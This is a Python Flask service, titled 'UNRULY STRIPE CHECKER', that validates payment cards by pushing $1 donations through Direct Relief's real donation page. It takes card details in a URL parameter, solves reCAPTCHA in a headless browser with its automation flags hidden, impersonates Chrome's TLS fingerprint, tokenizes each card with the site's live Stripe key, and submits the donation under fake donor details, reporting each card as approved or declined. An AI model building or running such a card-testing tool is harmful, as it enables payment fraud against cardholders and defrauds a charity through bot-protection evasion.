import os
import re
import uuid
import random
import json
import logging
from datetime import datetime

from flask import Flask, request, jsonify
from curl_cffi import requests as cf_requests

# Guard Playwright so the app boots even if system libs are missing
_PLAYWRIGHT_OK = False
try:
    from playwright.sync_api import sync_playwright
    _PLAYWRIGHT_OK = True
except Exception as _e:
    pass  # will warn at runtime when /stripe1 is called

app = Flask(__name__)
logging.basicConfig(level=logging.INFO, format='%(asctime)s [%(levelname)s] %(message)s')
log = logging.getLogger('stripe1')

# ─── CONFIG ──────────────────────────────────────────────
PAGE = 'https://donate.directrelief.org/give/647931'
CAMPAIGN = '647931'
STRIPE_KEY = 'pk_live_h5ocNWNpicLCfBJvLialXsb900SaJnJscz'
RECAPTCHA_KEY = '6LcwtHkpAAAAABHUXtvKCZQ645083zUdeimy8NlP'
GATEWAY_ID = '36031'
DESIGNATION_ID = 179267
APPLICATION_ID = '23603'
AMOUNT = 1


# ─── DYNAMIC HEADERS (regenerated per request) ──────────
def get_headers():
    version = random.randint(130, 152)
    ua = (f'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          f'(KHTML, like Gecko) Chrome/{version}.0.0.0 Safari/537.36')
    ch_ua = (f'"Chromium";v="{version}", "Not?A_Brand";v="24", '
             f'"Google Chrome";v="{version}"')
    return {
        'accept-language': 'en-US,en;q=0.9',
        'sec-ch-ua': ch_ua,
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'user-agent': ua,
    }


# ─── HELPERS ─────────────────────────────────────────────
def parse_card(text):
    parts = [p.strip() for p in text.split('|')]
    if len(parts) != 4:
        raise ValueError('format must be CC|MM|YY|CVC')

    number, month, year, cvc = (re.sub(r'\D', '', p) for p in parts)

    if not 12 <= len(number) <= 19:
        raise ValueError('card number must be 12-19 digits')
    if not month or not 1 <= int(month) <= 12:
        raise ValueError('expiry month must be 01-12')
    if not year or len(year) < 2:
        raise ValueError('expiry year required')
    if not 3 <= len(cvc) <= 4:
        raise ValueError('CVC must be 3-4 digits')

    # Handle both 2-digit and 4-digit year input
    if len(year) == 2:
        full_year = 2000 + int(year)
    else:
        full_year = int(year)

    return {
        'number': number,
        'exp_month': f'{int(month):02d}',
        'exp_year': str(full_year),
        'cvc': cvc,
    }


def stripe_id():
    return str(uuid.uuid4()) + uuid.uuid4().hex[:6]


def browser_recaptcha():
    """Launch headless Chromium, solve reCAPTCHA v3, grab cookies."""
    if not _PLAYWRIGHT_OK:
        raise RuntimeError(
            'Playwright unavailable — system libraries missing. '
            'Check nixpacks.toml has libasound2t64.'
        )

    headers = get_headers()
    browser = None
    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(
                headless=True,
                args=[
                    '--no-sandbox',
                    '--disable-setuid-sandbox',
                    '--disable-dev-shm-usage',
                    '--disable-gpu',
                    '--disable-blink-features=AutomationControlled',
                ]
            )
            context = browser.new_context(
                user_agent=headers['user-agent'],
                locale='en-US',
                viewport={'width': 1366, 'height': 900},
            )
            context.add_init_script(
                "Object.defineProperty(navigator, 'webdriver', {get: () => undefined})"
            )
            page = context.new_page()

            log.info("Navigating to donation page...")
            page.goto(PAGE, wait_until='domcontentloaded', timeout=60000)
            page.wait_for_timeout(2500)

            # Simulate human interaction
            page.mouse.move(320, 260)
            page.mouse.down()
            page.mouse.up()
            page.evaluate("document.dispatchEvent(new Event('focusin'))")

            # Load reCAPTCHA Enterprise
            page.add_script_tag(
                url=f'https://www.google.com/recaptcha/enterprise.js?render={RECAPTCHA_KEY}'
            )
            page.wait_for_function(
                "() => window.grecaptcha && window.grecaptcha.enterprise",
                timeout=30000,
            )
            page.wait_for_timeout(1500)

            # Execute reCAPTCHA v3
            token = page.evaluate(
                """async (key) => new Promise(resolve => {
                    grecaptcha.enterprise.ready(async () => {
                        try { resolve(await grecaptcha.enterprise.execute(key, {action: 'DONATE'})); }
                        catch(e) { resolve(null); }
                    });
                    setTimeout(() => resolve(null), 25000);
                })""",
                RECAPTCHA_KEY,
            )

            cookies = context.cookies()
            log.info("Got recaptcha token: %s...", (token or 'NULL')[:20])
            return token, cookies

    finally:
        if browser:
            try:
                browser.close()
            except Exception:
                pass


def make_session(cookies):
    """Build a curl_cffi session with impersonation + cookies from browser."""
    headers = get_headers()
    session = cf_requests.Session(impersonate='chrome120')

    # Transfer relevant cookies from Playwright context
    for cookie in cookies:
        domain = (cookie.get('domain') or '').lstrip('.')
        if ('directrelief.org' in domain
                or 'stripe.com' in domain
                or cookie.get('name') == '_GRECAPTCHA'):
            session.cookies.set(
                cookie['name'],
                cookie['value'],
                domain=domain or None,
                path=cookie.get('path', '/'),
            )

    # Prime the session — get CSRF token
    log.info("Priming session...")
    resp = session.get(PAGE, headers={
        **headers,
        'accept': 'text/html,application/xhtml+xml,*/*;q=0.8',
        'sec-fetch-dest': 'document',
        'sec-fetch-mode': 'navigate',
        'sec-fetch-site': 'none',
        'upgrade-insecure-requests': '1',
    }, timeout=30)
    log.info("Page load status: %d", resp.status_code)

    # If CSRF not set, try the campaign API to trigger it
    if not session.cookies.get('CSRF-TOKEN'):
        log.info("No CSRF cookie yet, hitting campaign API...")
        session.get(
            f'https://donate.directrelief.org/frs-api/campaign/{CAMPAIGN}',
            headers={**headers, 'referer': PAGE},
            timeout=20,
        )

    csrf = session.cookies.get('CSRF-TOKEN', '')
    if not csrf:
        raise RuntimeError(
            f'CSRF token missing after priming. Cookies: '
            f'{dict(session.cookies)}'
        )

    log.info("Got CSRF token")
    return session, csrf


def make_source(session, card):
    """Create a Stripe source (tokenized card)."""
    headers = get_headers()
    log.info("Creating Stripe source for card ****%s", card['number'][-4:])

    resp = session.post(
        'https://api.stripe.com/v1/sources',
        headers={
            **headers,
            'accept': 'application/json',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'priority': 'u=1, i',
            'referer': 'https://js.stripe.com/',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
        },
        data={
            'referrer': 'https://donate.directrelief.org',
            'type': 'card',
            'card[number]': card['number'],
            'card[cvc]': card['cvc'],
            'card[exp_month]': card['exp_month'],
            'card[exp_year]': card['exp_year'],
            'guid': stripe_id(),
            'muid': stripe_id(),
            'sid': stripe_id(),
            'payment_user_agent': 'stripe.js/8444022167; stripe-js-v3/8444022167; card-element',
            'client_attribution_metadata[client_session_id]': str(uuid.uuid4()),
            'client_attribution_metadata[merchant_integration_source]': 'elements',
            'client_attribution_metadata[merchant_integration_subtype]': 'card',
            'client_attribution_metadata[merchant_integration_version]': '2017',
            'key': STRIPE_KEY,
        },
        timeout=30,
    )

    data = resp.json()
    log.info("Stripe source response: status=%d, id=%s", resp.status_code, data.get('id'))

    if resp.status_code != 200 or not data.get('id'):
        err = data.get('error', {})
        msg = err.get('message') or str(data)
        raise RuntimeError(f'Stripe source failed: {msg}')

    if data.get('status') not in (None, 'chargeable', 'pending'):
        raise RuntimeError(f"Card status: {data.get('status')}")

    return data


def build_payload(source, token, email, estimate=None):
    """Build the checkout JSON payload."""
    # Use dynamic fee values from transaction estimate if available
    fot_amount = 0.34
    gross_adj = {
        'applied_application_fee_percent': '0.75',
        'applied_processor_fee_percent': '2.40',
        'applied_raw_processor_fee_flat': '0.30',
        'applied_flex_rate_percent': '0.00',
        'raw_processor_fee_amount': '0.33',
        'raw_application_fee_amount': '0.01',
        'raw_flex_rate_amount': '0.00',
    }

    if estimate and isinstance(estimate, dict):
        fot_amount = estimate.get('fee_on_top_amount', fot_amount)
        gross_adj.update({
            k: str(v) for k, v in estimate.items()
            if k in gross_adj and v is not None
        })

    return {
        'payment': {
            'raw_currency_code': 'USD',
            'paypal': {'status': 'ready'},
            'paypal_commerce': {'status': 'ready'},
            'venmo': {'status': 'ready'},
            'ach': {'status': 'ready'},
            'stripe': {'status': 'ready', 'source': source},
            'cc': {'status': 'inactive'},
            'creditee_team_id': None,
            'method': 'Stripe',
            'gateway': {
                'id': GATEWAY_ID,
                'name': 'STRIPE',
                'status': 'ACTIVE',
                'currency': 'USD',
            },
        },
        'frequency': 'one-time',
        'items': [{
            'type': 'donation',
            'product_name': 'Donation',
            'raw_final_price': AMOUNT,
            'previous_frequency_price': '',
        }],
        'fundraising_page_id': None,
        'fundraising_team_id': None,
        'designation_id': DESIGNATION_ID,
        'answers': [],
        'billing_address1': '21420 N 14th Ave',
        'billing_address2': '',
        'billing_city': 'Phoenix',
        'billing_state': 'AZ',
        'billing_postal_code': '85027',
        'billing_country': 'US',
        'comment': None,
        'member_name': 'adam pro',
        'member_email_address': email,
        'member_phone': '9876567876',
        'is_anonymous': False,
        'opt_in': False,
        'opt_in_wording': ('I would like to receive periodic emails from Direct Relief '
                           'with program news and insights.'),
        'application_id': APPLICATION_ID,
        'billing_first_name': 'adam',
        'billing_last_name': 'pro',
        'fee_on_top': True,
        'fixed_fot_percent': 0,
        'fixed_fot_enabled': False,
        'fee_on_top_amount': fot_amount,
        'gross_adjustment': gross_adj,
        'dedication': None,
        'company_name': None,
        'member_first_name': 'adam',
        'member_last_name': 'pro',
        'token': token,
        'idempotency_key': str(uuid.uuid4()),
        'dafTransactionDetails': {},
    }


def get_transaction_estimate(session, csrf):
    """Fetch fee estimates from the campaign API."""
    headers = get_headers()
    try:
        resp = session.get(
            f'https://donate.directrelief.org/frs-api/campaign/{CAMPAIGN}/transaction-estimates',
            params={
                'amex': 'false',
                'amount': str(AMOUNT),
                'currency': 'USD',
                'fot': 'true',
                'international': 'true',
                'payment_method': 'Stripe',
                'processor_name': 'STRIPE',
            },
            headers={
                **headers,
                'accept': 'application/json, text/plain, */*',
                'referer': PAGE,
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'same-origin',
                'x-xsrf-token': csrf,
            },
            timeout=20,
        )
        if resp.status_code == 200:
            data = resp.json()
            # Extract first estimate if array
            if isinstance(data, list) and data:
                return data[0]
            return data
    except Exception as e:
        log.warning("Transaction estimate failed (non-fatal): %s", e)
    return None


def read_message(status, body):
    """Parse error message from various response formats."""
    try:
        data = json.loads(body)
    except (ValueError, TypeError):
        return (body or '').strip('"')[:200] or f'HTTP {status}'

    if isinstance(data, str):
        return data[:200]

    if isinstance(data, dict):
        # Direct message fields
        for key in ('message', 'error', 'detail', 'reason'):
            value = data.get(key)
            if isinstance(value, str) and value.strip():
                return value.strip()[:200]
            # Nested Stripe-style: {"error": {"message": "..."}}
            if isinstance(value, dict):
                msg = value.get('message', '')
                if msg:
                    return msg[:200]
                errors = value.get('errors', [])
                if isinstance(errors, list) and errors:
                    first = errors[0]
                    if isinstance(first, dict):
                        return first.get('message', str(first))[:200]

    return f'HTTP {status}'


# ─── ROUTES ──────────────────────────────────────────────
@app.route('/stripe1', methods=['GET'])
def stripe1():
    """
    GET /stripe1?cc=number|mm|yy|cvc[&email=...]
    Returns: {"success": bool, "result": "..."}
    """
    cc = request.args.get('cc', '').strip()
    if not cc:
        return jsonify(success=False, result='Missing ?cc= parameter'), 400

    email = request.args.get('email', 'carterloius@hotmail.com').strip()

    try:
        card = parse_card(cc)
    except ValueError as exc:
        return jsonify(success=False, result=f'Invalid card: {exc}'), 400

    try:
        # Step 1: Solve reCAPTCHA in headless browser
        log.info("Step 1: Solving reCAPTCHA...")
        token, cookies = browser_recaptcha()
        if not token:
            return jsonify(success=False, result='reCAPTCHA token failed'), 500

        # Step 2: Build TLS-impersonated session
        log.info("Step 2: Building session...")
        session, csrf = make_session(cookies)

        # Step 3: Tokenize card via Stripe
        log.info("Step 3: Creating Stripe source...")
        source = make_source(session, card)

        # Step 4: Get transaction estimate (sets server-side state)
        log.info("Step 4: Getting transaction estimate...")
        estimate = get_transaction_estimate(session, csrf)

        # Step 5: Final checkout
        log.info("Step 5: Submitting checkout...")
        headers = get_headers()
        resp = session.post(
            f'https://donate.directrelief.org/frs-api/campaign/{CAMPAIGN}/checkout',
            headers={
                **headers,
                'accept': 'application/json, text/plain, */*',
                'content-type': 'application/json;charset=UTF-8',
                'origin': 'https://donate.directrelief.org',
                'referer': PAGE,
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'same-origin',
                'x-xsrf-token': csrf,
            },
            json=build_payload(source, token, email, estimate),
            timeout=30,
        )

    except Exception as exc:
        log.exception("Gateway error in /stripe1")
        return jsonify(success=False, result=f'Gateway error: {exc}'), 500

    status = resp.status_code
    body = resp.text
    log.info("Checkout response: %d — %s", status, body[:300])

    if status in (200, 201):
        return jsonify(success=True, result='Approved'), 200
    elif status == 402:
        msg = read_message(status, body)
        return jsonify(success=False, result=f'Declined — {msg}'), 200
    elif status == 400:
        msg = read_message(status, body)
        return jsonify(success=False, result=f'Rejected — {msg}'), 200
    else:
        msg = read_message(status, body)
        return jsonify(success=False, result=f'HTTP {status} — {msg}'), 200


@app.route('/')
def index():
    pw_status = 'OK' if _PLAYWRIGHT_OK else 'MISSING LIBS'
    return (
        '<h2>UNRULY STRIPE CHECKER — DirectRelief Gateway</h2>'
        f'<p>Playwright: <b>{pw_status}</b></p>'
        '<p>Use <code>/stripe1?cc=number|mm|yy|cvc&amp;email=...</code></p>'
    )


# ─── MAIN ────────────────────────────────────────────────
if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False, threaded=True)
